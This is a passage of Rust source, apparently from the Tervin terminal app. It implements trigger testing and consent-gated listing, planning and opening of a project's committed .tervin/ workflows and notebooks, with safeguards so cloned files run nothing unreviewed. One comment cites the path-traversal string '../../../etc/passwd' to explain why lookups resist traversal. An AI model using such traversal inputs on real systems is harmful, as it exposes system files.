#[tauri::command]
pub async fn triggers_save(
    state: State<'_, Arc<AppState>>,
    mut triggers: Vec<block_engine::Trigger>,
    revision: String,
) -> Result<TriggerSet> {
    if let Some(refusal) = trigger_set_refusal(&triggers) {
        return Err(refusal);
    }
    // On again answers the loop guard; a later switch-off by hand is not the guard's.
    for on in triggers.iter_mut().filter(|t| t.enabled) {
        on.tripped = None;
    }

    // On the blocking pool for the SQLite write, which is the only slow part; the
    // compile that follows it is microseconds and holds the trigger lock for the swap
    // alone.
    let saving = Arc::clone(&state);
    let stored = triggers.clone();
    let (active, consent) = blocking(move || {
        let active = saving
            .save_triggers_over(&revision, &stored)
            .map_err(CommandError::from)?
            .ok_or_else(|| CommandError::new(TRIGGERS_CHANGED, TRIGGERS_CHANGED_SENTENCE))?;
        Ok((active, saving.project_consent()))
    })
    .await?;

    let project = state.project_triggers();
    let revision = serde_json::to_string(&triggers)
        .map(|json| crate::state::trigger_revision(Some(&json)))
        .unwrap_or_default();
    Ok(trigger_set(
        triggers,
        None,
        revision,
        &active,
        project.as_ref().clone(),
        consent,
    ))
}

/// What one pattern matches in a sample of output, with nothing behind it.
///
/// No pane, no filesystem, no process: the pattern is compiled, the sample is fed to
/// the same [`block_engine::TriggerScanner`] a pane's output goes through, and the
/// hits come back with the line numbers and spans that scanner produces. Testing
/// against a second implementation of the matching would be testing the wrong thing —
/// the question the panel asks is what this trigger *would* do.
#[derive(Debug, Serialize)]
pub struct TriggerTest {
    /// Why the pattern was not compiled, when it was not. Empty `matches` means the
    /// same thing for a pattern that compiled and found nothing, which is why the
    /// reason is a field of its own rather than an absence to be inferred.
    pub problem: Option<String>,
    /// Every match, in the order the scanner found them.
    pub matches: Vec<block_engine::TriggerHit>,
    /// Matches found and not reported, because the sample produced more than a pane is
    /// allowed to report in a second. A sample that hits this is a pattern that will
    /// hit it against real output too, which is worth seeing here rather than later.
    pub suppressed: u32,
    /// The sample was longer than [`MAX_SAMPLE_BYTES`] and only its head was scanned.
    pub sample_truncated: bool,
}

/// Try a pattern against pasted output without attaching it to anything.
#[tauri::command]
pub fn triggers_test(pattern: String, sample: String) -> TriggerTest {
    let trigger = block_engine::Trigger::new(PATTERN_UNDER_TEST, pattern);
    let (compiled, problems) = block_engine::CompiledTriggers::compile(&[trigger]);
    if let Some(problem) = problems.first() {
        return TriggerTest {
            problem: Some(problem.sentence()),
            matches: Vec::new(),
            suppressed: 0,
            sample_truncated: false,
        };
    }

    // Cut on a character boundary: the sample is text the user pasted, and a hit's
    // `text` is measured in bytes of it — a half character at the end would put a
    // replacement character in a span the panel highlights.
    let mut end = sample.len().min(MAX_SAMPLE_BYTES);
    while end > 0 && !sample.is_char_boundary(end) {
        end -= 1;
    }
    let head = &sample[..end];

    let mut scanner = block_engine::TriggerScanner::new();
    let mut fired = scanner.feed(&compiled, head.as_bytes());
    // Output does not have to end in a newline and a pasted sample usually does not.
    let tail = scanner.finish(&compiled);
    fired.hits.extend(tail.hits);
    fired.suppressed += tail.suppressed;

    TriggerTest {
        problem: None,
        matches: fired.hits,
        suppressed: fired.suppressed,
        sample_truncated: end < sample.len(),
    }
}

// ============================================================ the project's .tervin/

/// One command line a file in `.tervin/` would run, with the name its author gave it.
///
/// Carried to the UI in full, unrendered and unquoted. Consent to a committed directory
/// is consent to command lines, and a listing that summarised them — "3 steps" — would
/// be asking the user to approve a number.
#[derive(Debug, Serialize)]
pub struct WorkspaceCommand {
    /// A workflow step's title, or a saved command's name. Absent where the file gives
    /// none, which is common and not a defect.
    pub name: Option<String>,
    pub command: String,
}

/// One file `.tervin/` holds, as a listing needs it.
///
/// Flattened from [`block_engine::Found`] rather than passed through. Discovery models
/// each kind as its own document, which serialises as an externally tagged union and
/// would put a second reading of that shape in TypeScript; what a listing needs from
/// every kind is the same handful of things.
#[derive(Debug, Serialize)]
pub struct WorkspaceEntry {
    /// Relative to `.tervin/`, which is how the file is named in the repository and in
    /// the pull request that added it.
    pub path: String,
    pub member: block_engine::Member,
    pub name: String,
    pub description: Option<String>,
    /// Empty only for a member that carries no commands at all, which is a layout: it
    /// arranges panes and starts nothing. A notebook's cells are here like a workflow's
    /// steps, because they are the same thing — a line that will reach a prompt.
    ///
    /// Empty for a `triggers.toml` too, and that is not the same as holding no command
    /// lines: a trigger's are in `triggers` below, where the pattern that fires them is.
    pub commands: Vec<WorkspaceCommand>,
    /// What a `triggers.toml` holds. Empty for every other member.
    pub triggers: Vec<WorkspaceTrigger>,
    /// How many panes a launch configuration would open. `None` for everything else.
    pub panes: Option<usize>,
    pub bytes: u64,
}

/// One trigger the project committed, as the listing shows it.
///
/// Not folded into [`WorkspaceCommand`], because a trigger is not a command line
/// somebody will choose to run: it is a pattern, and a list of things that happen when
/// output matches it — three of which run nothing, one of which is a command, and one of
/// which is a prompt that can carry the matched command's output to a provider. A row
/// that showed only the command would hide the last of those, which is the one the
/// project's reader has most reason to see.
#[derive(Debug, Serialize)]
pub struct WorkspaceTrigger {
    pub name: String,
    /// The regular expression, unrendered. It is what decides *when* everything below
    /// happens, so it is shown beside them rather than summarised.
    pub pattern: String,
    /// False for a trigger the file itself switched off. Listed, and matching nothing.
    pub enabled: bool,
    /// Every action, in full: the command line a `run` names and the prompt a
    /// `start_thread` names, with its `attach_output` as written.
    pub actions: Vec<block_engine::TriggerAction>,
}

/// A file in `.tervin/` that could not be used, and the sentence saying why.
///
/// The sentence comes from `block-engine` rather than being rebuilt here, so the words
/// a user reads about a broken file are written once. Shown rather than hidden, for the
/// reason the MCP row in `ProjectInstructions` is: a runtime that silently ignores its
/// own broken config leaves the author of that config with nothing to go on.
#[derive(Debug, Serialize)]
pub struct WorkspaceProblem {
    pub path: String,
    pub member: block_engine::Member,
    pub sentence: String,
}

/// What the open project's `.tervin/` holds, and what the user has said about it.
#[derive(Debug, Serialize)]
pub struct WorkspaceDirectory {
    /// The project this describes, abbreviated for display, so a listing can never be
    /// ambiguous about which directory it is about.
    pub project_root: String,
    /// False when the project has no `.tervin/` at all, which reads differently from an
    /// empty one and is a different thing to say.
    pub present: bool,
    pub entries: Vec<WorkspaceEntry>,
    pub problems: Vec<WorkspaceProblem>,
    /// True when discovery stopped at one of its caps, so the lists are partial.
    pub truncated: bool,
    /// Every command line the directory holds. The number a consent decision needs:
    /// "12 commands across 4 workflows" is answerable and "some workflows" is not.
    pub command_count: usize,
    pub consent: crate::state::Consent,
    /// The project's own triggers that are enabled and not running, each with the
    /// sentence saying why.
    ///
    /// Here rather than on the notice rail, which is where the same report for the
    /// user's own triggers goes. A pattern in `.tervin/` that does not compile is the
    /// mistake of whoever committed it, and the person who would read the rail has just
    /// cloned their repository — the argument `WorkspaceDirectory.tsx` makes for being a
    /// panel somebody opens rather than a dialog that opens itself.
    pub trigger_problems: Vec<TriggerProblemView>,
    /// The fingerprint the listing was read at, handed back with an answer so the
    /// answer cannot land on bytes that arrived after it was read. See
    /// [`workspace_dir_consent`].
    pub digest: String,
    /// Where the answer about this project is stored, handed back with an answer so it
    /// is about this project and not the one open by the time it is pressed (#492).
    pub consent_key: String,
    /// The answer stored there as the listing read it, which `consent` is read from, handed
    /// back with a grant so that an answer given since in another window stands (#493).
    pub answer_seen: Option<String>,
}

/// Read `.tervin/` and pair it with the answer that stands for this project.
///
/// `active` is the trigger set actually matching output, which is where the project's
/// own triggers land once they are compiled. It is read rather than recompiled here for
/// the reason `trigger_set` gives: a panel that compiled the file a second time to find
/// out what is wrong with it could disagree with the set that is running.
fn workspace_view(
    store: &block_engine::Store,
    root: &Path,
    active: &crate::state::ActiveTriggers,
) -> WorkspaceDirectory {
    // Resolved once, before anything is read, so the files listed, the answer shown and the
    // key an answer is sent back to are one directory's.
    let shown = root;
    let root = &std::fs::canonicalize(shown).unwrap_or_else(|_| shown.to_path_buf());
    let consent_key = crate::state::consent_key(root);
    let answer_seen = crate::state::stored_answer(store, &consent_key);
    let found = block_engine::workspace_dir::discover(root);
    let consent = crate::state::consent_in(answer_seen.as_deref(), &found.digest);
    let relative = |path: &Path| {
        path.strip_prefix(&found.root)
            .unwrap_or(path)
            .display()
            .to_string()
    };

    WorkspaceDirectory {
        consent_key,
        answer_seen,
        project_root: tervin_core::paths::abbreviate(shown),
        present: found.present,
        command_count: found.command_count(),
        entries: found
            .entries
            .iter()
            .map(|e| {
                let mut triggers = Vec::new();
                let (description, commands, panes) = match &e.document {
                    block_engine::Document::Workflow(w) => (
                        w.description.clone(),
                        w.steps
                            .iter()
                            .map(|s| WorkspaceCommand {
                                name: s.name.clone(),
                                command: s.command.clone(),
                            })
                            .collect(),
                        None,
                    ),
                    block_engine::Document::Commands(cs) => (
                        None,
                        cs.iter()
                            .map(|c| WorkspaceCommand {
                                name: Some(c.name.clone()),
                                command: c.template.clone(),
                            })
                            .collect(),
                        None,
                    ),
                    block_engine::Document::Layout(l) => (None, Vec::new(), Some(l.panes)),
                    // A notebook's cells are command lines, and consent to `.tervin/` is
                    // consent to command lines. Listing it as a title and a byte count
                    // would be asking someone to enable commands they were never shown.
                    block_engine::Document::Notebook(n) => (
                        None,
                        n.cells()
                            .map(|c| WorkspaceCommand {
                                name: None,
                                command: c.command.clone(),
                            })
                            .collect(),
                        None,
                    ),
                    // Every trigger in the file, with its pattern and its actions
                    // unrendered. The same argument as a notebook's cells, one step
                    // further along: a committed trigger's command line reaches a prompt
                    // without anybody choosing it that time, so the question of what it
                    // is and what fires it is the question this panel exists to ask.
                    block_engine::Document::Triggers(ts) => {
                        triggers = ts
                            .iter()
                            .enumerate()
                            .map(|(i, t)| {
                                let trigger = t.to_trigger(i);
                                WorkspaceTrigger {
                                    name: trigger.name,
                                    pattern: trigger.pattern,
                                    enabled: trigger.enabled,
                                    actions: trigger.actions,
                                }
                            })
                            .collect();
                        (None, Vec::new(), None)
                    }
                    // Each sidecar's whole command line, as Tervin Rules will read it: consent
                    // to `.tervin/` is consent to the program and its arguments (spec 041).
                    block_engine::Document::Sidecars(rows) => (
                        None,
                        rows.iter()
                            .map(|r| WorkspaceCommand {
                                name: Some(r.name.clone()),
                                command: r.command_line(),
                            })
                            .collect(),
                        None,
                    ),
                };
                WorkspaceEntry {
                    path: relative(&e.path),
                    member: e.member,
                    name: e.name.clone(),
                    description,
                    commands,
                    triggers,
                    panes,
                    bytes: e.bytes,
                }
            })
            .collect(),
        problems: found
            .problems
            .iter()
            .map(|p| WorkspaceProblem {
                path: relative(&p.path),
                member: p.member,
                sentence: p.sentence(),
            })
            .collect(),
        truncated: found.truncated,
        consent,
        trigger_problems: active
            .problems
            .iter()
            .filter(|p| p.source == block_engine::TriggerSource::Project)
            .map(TriggerProblemView::from)
            .collect(),
        digest: found.digest,
    }
}

/// List what the open project's `.tervin/` contains.
///
/// Reading, and only reading. `.tervin/` arrives with `git clone` and every file in it
/// is a command line, so opening a project has to be able to say what is there without
/// any of it running — which is a property of the route rather than a promise: discovery
/// starts no process and this command adds none, and `block-engine`'s
/// `no_route_here_writes_or_runs_anything` fails the build if that changes.
#[tauri::command]
pub async fn workspace_dir(state: State<'_, Arc<AppState>>) -> Result<WorkspaceDirectory> {
    let root = state.project_root();
    let store = state.store.clone();
    let active = state.triggers();
    // A directory walk and a database read, so off the UI thread.
    blocking(move || Ok(workspace_view(&store, &root, &active))).await
}

/// Record, or withdraw, the user's answer about this project's `.tervin/`.
///
/// `digest` is the fingerprint the listing carried when it was shown, and granting is
/// refused if the directory has changed since. Without that check, a file rewritten
/// between the listing being drawn and the button being pressed would be approved by a
/// click that was about different text — the same inheritance the digest exists to stop,
/// through a narrower window.
///
/// Withdrawing takes no such check: taking an answer back is safe whatever the files say.
/// A grant is refused where the answer stored is no longer `seen`, the one the listing was
/// read beside: an answer given in another window since is the later one (#290, #493).
///
/// What consent enables is [`workflow_plan`], the only route by which a line out of a
/// committed workflow or notebook becomes a line the UI will submit, and the `run` and
/// `start_thread` actions of a trigger in `.tervin/triggers.toml`. It starts nothing on
/// its own: a workflow is still run by hand, every step of it still goes to Tervin Rules,
/// and so does every command a project trigger fires.
#[tauri::command]
pub async fn workspace_dir_consent(
    state: State<'_, Arc<AppState>>,
    granted: bool,
    digest: String,
    project: String,
    seen: Option<String>,
) -> Result<WorkspaceDirectory> {
    let state = Arc::clone(&state);
    blocking(move || answer_workspace_dir(&state, granted, &digest, &project, seen.as_deref()))
        .await
}

/// What [`workspace_dir_consent`] does, without a window.
///
/// `project` is [`WorkspaceDirectory::consent_key`] of the listing the answer was given
/// under. A withdrawal goes to that project whichever is open, because taking an answer
/// back is safe anywhere. A grant is refused unless that project is the open one, so it is
/// never given to a project nobody listed (#492). `seen` is
/// [`WorkspaceDirectory::answer_seen`] of that listing.
pub fn answer_workspace_dir(
    state: &AppState,
    granted: bool,
    digest: &str,
    project: &str,
    seen: Option<&str>,
) -> Result<WorkspaceDirectory> {
    let root = state.project_root();
    let store = &state.store;
    let mut overtaken = false;
    // Whether this changes the answer: enabling what is already enabled for these files
    // stops nothing that waits on it.
    let mut changed = true;
    if granted {
        if crate::state::consent_key(&root) != project {
            return Err(CommandError::new(
                "project_changed",
                "Another project was opened after .tervin/ was listed. Nothing was enabled; \
                 the listing has been re-read so you can look at what is open now.",
            ));
        }
        let found = block_engine::workspace_dir::discover(&root);
        if found.digest != digest {
            return Err(CommandError::new(
                "workspace_changed",
                ".tervin/ changed while you were reading it. Nothing was enabled; \
                 the listing has been re-read so you can look at what is there now.",
            ));
        }
        changed = !matches!(
            crate::state::consent_at(store, project, &found.digest),
            crate::state::Consent::Given { .. }
        );
        overtaken = crate::state::grant_consent(store, project, &found.digest, seen)?.is_none();
    } else {
        // Only ever a key an answer is stored under: this is a delete, and the window
        // names it.
        if !crate::state::is_consent_key(project) {
            return Err(CommandError::new(
                "not_a_project",
                "That is not where an answer about a .tervin/ is kept. Nothing was changed.",
            ));
        }
        crate::state::withdraw_consent(store, project)?;
    }
    // After the write: a match that read the answer before it is stopped by this. A grant
    // got here only where `project` is the open one's.
    if changed {
        state.answered_about(project);
    }
    // Whatever the answer was, the directory has just been read by somebody who was
    // looking at it, so the triggers in force become the ones in the file they read.
    // Withdrawing reloads for the same reason granting does: a listing is what the
    // panel then shows, and it has to describe the set that is actually matching.
    let active = state.reload_project_triggers();
    if overtaken {
        return Err(CommandError::new(
            "consent_withdrawn",
            "The answer for .tervin/ was changed in another window after this listing was \
             read. Nothing was enabled; the listing has been re-read so you can look at the \
             answer that stands now.",
        ));
    }
    Ok(workspace_view(store, &root, &active))
}

// ============================================================ workflows

/// One workflow the project committed, as the surface that offers it needs it.
///
/// Flattened from [`block_engine::Workflow`] rather than passed through, for the reason
/// [`WorkspaceEntry`] gives: a listing needs a handful of fields, and shipping the
/// parsed document would put a second reading of its shape in TypeScript.
///
/// `unused_arguments` and `unrecognised` are carried rather than dropped. Both are the
/// author's problem to fix and nothing else in the product would ever tell them: an
/// argument no command mentions is a typo with a carefully written default, and a
/// top-level key this version does not act on is a Warp field Tervin ignores.
#[derive(Debug, Serialize)]
pub struct WorkflowView {
    /// Relative to `.tervin/`, which is both how the repository names the file and the
    /// handle [`workflow_plan`] takes. Unique within a listing, so it is the id.
    pub path: String,
    pub name: String,
    pub description: Option<String>,
    pub tags: Vec<String>,
    /// Which of the two forms the file is written in. Shown rather than smoothed over:
    /// a Warp file is one command, and a `steps:` file is a sequence that halts.
    pub format: block_engine::workflow::Format,
    pub steps: Vec<WorkspaceCommand>,
    /// The holes, in the order the commands first mention them.
    pub parameters: Vec<block_engine::WorkflowParameter>,
    pub unused_arguments: Vec<String>,
    pub unrecognised: Vec<String>,
    /// Where the file says it came from. Shown, never fetched.
    pub source_url: Option<String>,
    /// Shells the author says the commands are valid for; empty means any, which is
    /// what Warp's format means by an empty list.
    pub shells: Vec<String>,
    pub bytes: u64,
}

/// Every workflow in the open project's `.tervin/`, with the answer that stands for it.
#[derive(Debug, Serialize)]
pub struct WorkflowList {
    pub project_root: String,
    /// False when the project has no `.tervin/` at all, which is not an empty one.
    pub present: bool,
    pub workflows: Vec<WorkflowView>,
    /// Workflow files that could not be read, with `block-engine`'s own sentence. Beside
    /// the list rather than instead of it: nine good workflows and one broken one is a
    /// listing of nine and a sentence about the tenth.
    pub problems: Vec<WorkspaceProblem>,
    /// True when discovery stopped at one of its caps, so the list is partial.
    pub truncated: bool,
    pub consent: crate::state::Consent,
    pub digest: String,
}

/// A workflow with its holes filled: the exact lines a run would submit.
#[derive(Debug, Serialize)]
pub struct WorkflowPlan {
    pub path: String,
    pub name: String,
    pub format: block_engine::workflow::Format,
    pub steps: Vec<block_engine::workflow::FilledStep>,
    /// Every hole still standing anywhere in the plan, each named once.
    ///
    /// Not an error. `saved::render` leaves an unfilled hole visible so the command
    /// fails at the prompt rather than running with an argument missing, and this is
    /// what lets the surface say so before rather than after.
    pub unfilled: Vec<String>,
    /// The fingerprint `.tervin/` had when these lines were produced.
    pub digest: String,
}

/// List the workflows this project committed.
#[tauri::command]
pub async fn workflows(state: State<'_, Arc<AppState>>) -> Result<WorkflowList> {
    let root = state.project_root();
    let store = state.store.clone();
    // A directory walk and a database read, so off the UI thread.
    blocking(move || Ok(workflow_list(&store, &root))).await
}

/// Read `.tervin/` and describe the workflows in it.
fn workflow_list(store: &block_engine::Store, root: &Path) -> WorkflowList {
    let found = block_engine::workspace_dir::discover(root);
    let consent = crate::state::read_consent(store, root, &found.digest);
    let relative = |path: &Path| {
        path.strip_prefix(&found.root)
            .unwrap_or(path)
            .display()
            .to_string()
    };

    WorkflowList {
        project_root: tervin_core::paths::abbreviate(root),
        present: found.present,
        workflows: found
            .entries
            .iter()
            .filter_map(|e| {
                let block_engine::Document::Workflow(w) = &e.document else {
                    return None;
                };
                Some(WorkflowView {
                    path: relative(&e.path),
                    name: w.name.clone(),
                    description: w.description.clone(),
                    tags: w.tags.clone(),
                    format: w.format,
                    steps: w
                        .steps
                        .iter()
                        .map(|s| WorkspaceCommand {
                            name: s.name.clone(),
                            command: s.command.clone(),
                        })
                        .collect(),
                    parameters: w.parameters.clone(),
                    unused_arguments: w.unused_arguments.clone(),
                    unrecognised: w.unrecognised.clone(),
                    source_url: w.source_url.clone(),
                    shells: w.shells.clone(),
                    bytes: e.bytes,
                })
            })
            .collect(),
        problems: found
            .problems
            .iter()
            .filter(|p| p.member == block_engine::Member::Workflow)
            .map(|p| WorkspaceProblem {
                path: relative(&p.path),
                member: p.member,
                sentence: p.sentence(),
            })
            .collect(),
        truncated: found.truncated,
        consent,
        digest: found.digest,
    }
}

/// Refuse unless an answer is on record for `.tervin/` as `digest` describes it.
///
/// Shared by [`plan_workflow`] and [`committed_layout`], so the two routes by which a
/// committed file's text reaches something that acts on it ask the same question in the
/// same words. A stale answer is refused exactly like none, and worded differently.
fn require_enabled(store: &block_engine::Store, root: &Path, digest: &str) -> Result<()> {
    match crate::state::read_consent(store, root, digest) {
        crate::state::Consent::Given { .. } => Ok(()),
        crate::state::Consent::Stale { .. } => Err(CommandError::new(
            "workspace_not_enabled",
            "This project's .tervin/ has changed since it was enabled, so the answer \
             given then does not cover these commands. Open “Project directory” in \
             the command palette to read what is there now.",
        )),
        crate::state::Consent::Unasked => Err(CommandError::new(
            "workspace_not_enabled",
            "This project's .tervin/ is not enabled. Open “Project directory” in the \
             command palette to read the command lines it holds, and enable them there.",
        )),
    }
}

/// Fill a workflow's holes and return the lines a run would submit.
///
/// This is the gate on `.tervin/`, and it is the only route by which a committed file
/// becomes text the UI will put at a prompt. It refuses unless an answer is on record
/// for the directory *as it is now* — a `git pull` that rewrote a workflow leaves the
/// stored digest not matching, which reads as [`crate::state::Consent::Stale`] and is
/// refused exactly like never having been asked.
///
/// What this is not: containment of a hostile webview, which can call `pty_write`
/// directly and does not need a workflow to do it. What it removes is a path where the
/// contents of a directory that arrived with `git clone` reach a shell without anyone
/// having read them.
///
/// Nothing here runs. The rendered lines go back to the caller, which shows them, and
/// each one then goes through Tervin Rules on its way to the pane.
#[tauri::command]
pub async fn workflow_plan(
    state: State<'_, Arc<AppState>>,
    path: String,
    values: Vec<(String, String)>,
) -> Result<WorkflowPlan> {
    let root = state.project_root();
    let store = state.store.clone();
    blocking(move || plan_workflow(&store, &root, &path, &values)).await
}

/// [`workflow_plan`] without the Tauri wrapper, so tests drive real files and a real
/// database rather than an `AppState`.
fn plan_workflow(
    store: &block_engine::Store,
    root: &Path,
    path: &str,
    values: &[(String, String)],
) -> Result<WorkflowPlan> {
    let found = block_engine::workspace_dir::discover(root);
    require_enabled(store, root, &found.digest)?;

    // Matched against what discovery found, never joined onto the filesystem. A path
    // this listing does not contain is not a traversal to catch — it is a file this
    // command has no reason to open.
    let entry = workflow_in(&found, path)?;

    let block_engine::Document::Workflow(workflow) = &entry.document else {
        // `Workspace::of` filters on the member, and the member is decided by which
        // directory the file was read from, so this is unreachable rather than
        // defensive. Named rather than unwrapped, because `panic = "abort"` in release
        // means the alternative costs the window.
        return Err(CommandError::new(
            "no_such_workflow",
            format!("{path} is in .tervin/workflows/ and is not a workflow."),
        ));
    };

    let steps = block_engine::workflow::fill(workflow, values);
    let mut unfilled: Vec<String> = Vec::new();
    for step in &steps {
        for name in &step.unfilled {
            if !unfilled.contains(name) {
                unfilled.push(name.clone());
            }
        }
    }

    Ok(WorkflowPlan {
        path: path.to_string(),
        name: workflow.name.clone(),
        format: workflow.format,
        steps,
        unfilled,
        digest: found.digest,
    })
}

// ============================================================ notebooks

/// One notebook in `.tervin/notebooks/`, as a listing needs it.
#[derive(Debug, Serialize)]
pub struct NotebookEntry {
    /// Relative to `.tervin/`, which is how the repository names the file and the handle
    /// every other notebook command takes.
    pub path: String,
    /// The document's first heading, or its file name where it has no heading.
    pub name: String,
    /// How many runnable cells it holds. Command lines, and named as such in the
    /// interface: a row saying "3 cells" is a row about three commands.
    pub cells: usize,
    /// How many runs the file records a reference to.
    pub runs: usize,
    pub bytes: u64,
}

/// Every notebook the open project committed, with the answer that stands for it.
#[derive(Debug, Serialize)]
pub struct NotebookList {
    pub project_root: String,
    /// False when the project has no `.tervin/` at all, which is not an empty one.
    pub present: bool,
    pub notebooks: Vec<NotebookEntry>,
    /// Notebook files that could not be read at all — too large, or not text. A
    /// notebook that is *malformed* is not here: every markdown file is a document, and
    /// what could not be read inside one travels with it as [`NotebookView::problems`].
    pub problems: Vec<WorkspaceProblem>,
    pub truncated: bool,
    pub consent: crate::state::Consent,
    pub digest: String,
}

/// How much of a prior run's output a notebook shows before being asked for more.
///
/// The same 2,000 characters a Block summary carries, deliberately: this is the same
/// question — "what did it print?" — asked from a different surface, and two different
/// answers to it would read as two different runs. The whole of it is one `block_output`
/// away, which is why this can be a preview rather than a truncation nobody can undo.
const RUN_PREVIEW_CHARS: usize = 2000;

/// What a run reference in a notebook resolves to.
///
/// The split is the honest part of this slice. A reference names a Block; the Block is
/// the authority on what happened, and where it is still in the history store everything
/// shown comes from it. Where it is not, everything shown is a claim the *file* makes,
/// and the two must not be presented in the same words.
#[derive(Debug, Serialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum RunEvidence {
    /// The Block is in this machine's history. Every field here is the Block's own.
    Block {
        block_id: String,
        command: String,
        status: block_engine::BlockStatus,
        exit_code: Option<i32>,
        started_at: String,
        duration_ms: Option<u64>,
        /// The head of what it printed, escape sequences already removed.
        preview: String,
        /// Everything it printed, in bytes. Beside the preview so "there is more" is a
        /// number rather than an ellipsis.
        output_bytes: u64,
        /// True when `preview` is not the whole of it.
        preview_truncated: bool,
    },
    /// No Block with that id is in this machine's history.
    ///
    /// Deliberately not called "aged out". Retention is one reason the id resolves to
    /// nothing and the other is that the run happened somewhere else — a notebook is
    /// committed, so a reference can arrive with a pull from a machine this one has
    /// never seen. Tervin cannot tell those apart, and picking one would be inventing
    /// the more comfortable half of an answer.
    ///
    /// Every field below is what the file says, not what was observed here.
    Unresolved {
        block_id: String,
        command: String,
        status: Option<String>,
        exit_code: Option<i32>,
        at: Option<String>,
    },
}

/// One cell, with what is known about running it.
#[derive(Debug, Serialize)]
pub struct NotebookCellView {
    /// Position among the cells, counting from zero. The handle [`notebook_plan`] takes,
    /// because a cell has no name and its command is not unique — a notebook that runs
    /// `make test` twice has two cells that are the same string.
    pub index: usize,
    /// The fence's info string, carried so a document saved from this view writes the
    /// file back as it was.
    pub info: String,
    pub command: String,
    /// The references the file holds, which is what a save writes back.
    pub runs: Vec<block_engine::notebook::RunRef>,
    /// What each of those references resolves to now, in the same order.
    pub evidence: Vec<RunEvidence>,
}

/// One part of a notebook as the panel draws it.
#[derive(Debug, Serialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum NotebookSegmentView {
    Prose { text: String },
    Cell(NotebookCellView),
}

/// One notebook, read and resolved.
///
/// This is the document *and* what is known about it: a caller saves by handing the
/// segments back, and the display-only fields on a cell are ignored on the way in. One
/// shape rather than two means a panel cannot save a document that differs from the one
/// it was showing.
#[derive(Debug, Serialize)]
pub struct NotebookView {
    pub path: String,
    /// The document's first heading, where it has one.
    pub title: Option<String>,
    pub segments: Vec<NotebookSegmentView>,
    /// Parts of the file that could not be read as a cell or a reference, with the line
    /// each starts on. Carried rather than swallowed: the file is committed, so somebody
    /// hand-edited the line and is the reader of this.
    pub problems: Vec<block_engine::notebook::Problem>,
    pub bytes: u64,
    /// The file exactly as this view was parsed from it, which a save names as what it
    /// replaces (#246). `None` for a notebook that is a link, which the held read refuses
    /// and discovery admits: its view is discovery's, and its save, having nothing to
    /// compare, is refused as `already_exists` (#673).
    pub text: Option<String>,
    pub consent: crate::state::Consent,
    pub digest: String,
    /// References dropped by [`block_engine::notebook::MAX_RUNS_PER_CELL`] on the write
    /// that produced this view. Zero everywhere else.
    pub runs_dropped: usize,
}

/// The exact line running one cell would submit.
#[derive(Debug, Serialize)]
pub struct NotebookPlan {
    pub path: String,
    pub cell: usize,
    /// What to call the run in a sentence about it.
    pub name: String,
    /// The command as the file has it *now*, which is the point of asking: a notebook
    /// edited since it was opened must not run the text that was on screen.
    pub command: String,
    pub digest: String,
}

/// List the notebooks this project committed.
#[tauri::command]
pub async fn notebooks(state: State<'_, Arc<AppState>>) -> Result<NotebookList> {
    let root = state.project_root();
    let store = state.store.clone();
    // A directory walk and a database read, so off the UI thread.
    blocking(move || Ok(notebook_list(&store, &root))).await
}

/// Read `.tervin/` and describe the notebooks in it.
fn notebook_list(store: &block_engine::Store, root: &Path) -> NotebookList {
    let found = block_engine::workspace_dir::discover(root);
    let consent = crate::state::read_consent(store, root, &found.digest);
    let relative = |path: &Path| {
        path.strip_prefix(&found.root)
            .unwrap_or(path)
            .display()
            .to_string()
    };

    NotebookList {
        project_root: tervin_core::paths::abbreviate(root),
        present: found.present,
        notebooks: found
            .entries
            .iter()
            .filter_map(|e| {
                let block_engine::Document::Notebook(notebook) = &e.document else {
                    return None;
                };
                Some(NotebookEntry {
                    path: relative(&e.path),
                    name: e.name.clone(),
                    cells: notebook.cell_count(),
                    runs: notebook.run_count(),
                    bytes: e.bytes,
                })
            })
            .collect(),
        problems: found
            .problems
            .iter()
            .filter(|p| p.member == block_engine::Member::Notebook)
            .map(|p| WorkspaceProblem {
                path: relative(&p.path),
                member: p.member,
                sentence: p.sentence(),
            })
            .collect(),
        truncated: found.truncated,
        consent,
        digest: found.digest,
    }
}

/// Open one notebook: the document, and what its recorded runs resolve to now.
///
/// Not gated on consent, and that is the line this draws: reading a document is reading,
/// exactly as [`fs_read_text`] reads any file in the project. What consent gates is
/// [`notebook_plan`], which is the only route by which a cell becomes a line the UI will
/// submit — so a notebook that arrived with a clone can be read in full and run by
/// nobody.
#[tauri::command]
pub async fn notebook_open(state: State<'_, Arc<AppState>>, path: String) -> Result<NotebookView> {
    let root = state.project_root();
    let store = state.store.clone();
    blocking(move || open_notebook(&store, &root, &path)).await
}

/// [`notebook_open`] without the Tauri wrapper, so tests drive real files and a real
/// database rather than an `AppState`.
fn open_notebook(store: &block_engine::Store, root: &Path, path: &str) -> Result<NotebookView> {
    let found = block_engine::workspace_dir::discover(root);
    let consent = crate::state::read_consent(store, root, &found.digest);
    let entry = notebook_in(&found, path)?;
    let block_engine::Document::Notebook(_) = &entry.document else {
        // `Workspace::of` filters on the member and the member is decided by which
        // directory the file was read from, so this is unreachable rather than
        // defensive. Named rather than unwrapped: `panic = "abort"` in release means the
        // alternative costs the window.
        return Err(CommandError::new(
            "no_such_notebook",
            format!("{path} is in .tervin/notebooks/ and is not a notebook."),
        ));
    };

    view_of_notebook(store, root, path, entry, consent, found.digest.clone(), 0)
}

/// The entry a notebook handle names, or the reason there is none.
///
/// Matched against the listing discovery just produced and never joined onto the
/// filesystem, which is [`workflow_plan`]'s rule and the reason `../../../etc/passwd` is
/// not a traversal to catch here: it is simply not in the list. A file that *is* in
/// `.tervin/notebooks/` and could not be read comes back with the sentence saying why,
/// rather than as "no such notebook" about a file the user can see.
fn notebook_in<'a>(
    found: &'a block_engine::workspace_dir::Workspace,
    path: &str,
) -> Result<&'a block_engine::Found> {
    let relative = |p: &Path| {
        p.strip_prefix(&found.root)
            .unwrap_or(p)
            .to_string_lossy()
            .to_string()
    };
    if let Some(entry) = found
        .of(block_engine::Member::Notebook)
        .find(|e| relative(&e.path) == path)
    {
        return Ok(entry);
    }
    if let Some(problem) = found
        .problems
        .iter()
        .find(|p| p.member == block_engine::Member::Notebook && relative(&p.path) == path)
    {
        return Err(CommandError::new("notebook_unreadable", problem.sentence()));
    }
    Err(CommandError::new(
        "no_such_notebook",
        format!(".tervin/ has no notebook at {path}."),
    ))
}

/// Build the panel's view of one notebook, resolving every run reference as it goes.
///
/// The file is read here, held to `.tervin/`, and the view parsed from that read rather
/// than from discovery's, so [`NotebookView::text`], which a save names as what it
/// replaces, is the text the segments came from (#246). Where that read is refused, a link
